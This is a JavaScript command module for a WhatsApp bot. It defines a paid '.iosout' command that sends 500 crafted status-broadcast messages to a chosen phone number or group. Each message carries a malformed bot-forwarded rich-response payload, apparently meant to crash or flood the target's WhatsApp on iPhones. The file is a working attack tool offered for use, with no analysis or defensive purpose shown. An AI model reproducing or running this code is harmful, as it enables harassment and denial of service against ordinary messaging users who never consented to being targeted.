'use strict';

const configStore = require('../configStore');
const PREMIUM_PANEL_URL = String(
  process.env.PREMIUM_PANEL_URL || process.env.MINI_PAIR_URL || process.env.PORTAL_URL || process.env.APP_URL || 'https://www.aliwhere.com/'
).trim().replace(/\/+$/, '');

function requirePremium(ctx) {
  const sender = configStore.normalizeDigits(ctx.senderDigits);
  if (sender && configStore.isPremium(sender)) return true;
  const link = sender ? `${PREMIUM_PANEL_URL}/?ref=${encodeURIComponent(sender)}` : PREMIUM_PANEL_URL;
  ctx.reply(
    `*1st get premium access* ✨\n\n` +
    `*_use command .getpremium_* 🙌`
  );
  return false;
}

async function ios(sock, target) {
  const quantia = 500;
  const tempo = 100;

  const sleep = (ms) => new Promise(r => setTimeout(r, ms));

  const jidList = Array.isArray(target) ? target : [target];
  let success = 0;
  let fail = 0;

  const payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "Godline",
                sections: [
                  {
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: Array.from({ length: 5 }, () => ({})),
                  },
                ],
              })
            ).toString("base64"),
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: { botJid: "0@bot" },
          },
        },
      },
    },
  };

  const options = {
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: jidList.map((x) => ({
              tag: "to",
              attrs: { jid: x },
            })),
          },
        ],
      },
    ],
  };

  for (let i = 0; i < quantia; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, options);
      success++;
    } catch (err) {
      fail++;
      console.log(`❌ [IOSOUT ${i + 1}/${quantia}] failed: ${err.message}`);
    }
    await sleep(tempo);
  }

  return { success, fail };
}

module.exports = [{
  name: 'iosout',
  category: 'premium',
  desc: 'iOS out command',
  handler: async (ctx) => {
    const { args, reply, sock, from } = ctx;

    if (!requirePremium(ctx)) return;
    
    // Parse target from args
    let rawTarget = String(args?.[0] || '').trim();
    let target = '';

    if (rawTarget) {
      if (rawTarget.includes('@s.whatsapp.net') || rawTarget.includes('@g.us')) {
        target = rawTarget;
      } else {
        const cleanedNumber = rawTarget.replace(/\D/g, '');
        if (cleanedNumber.length > 5) {
          target = cleanedNumber + '@s.whatsapp.net';
        }
      }
    } else if (from && (from.includes('@s.whatsapp.net') || from.includes('@g.us'))) {
      target = from;
    }

    if (!target) {
      return reply('❌ Valid number ya group JID do.\nExample: .iosout 923001234567');
    }

    await reply(`📱 Starting iOS Out on ${target}...`);
    
    try {
      const res = await ios(sock, target);
      await reply(`✅ iOS Out Done!\nTarget: ${target}\nSuccess: ${res.success}\nFail: ${res.fail}`);
    } catch (err) {
      console.error('[IOSOUT ERROR]', err);
      await reply(`❌ Error: ${err.message}`);
    }
  }
}];
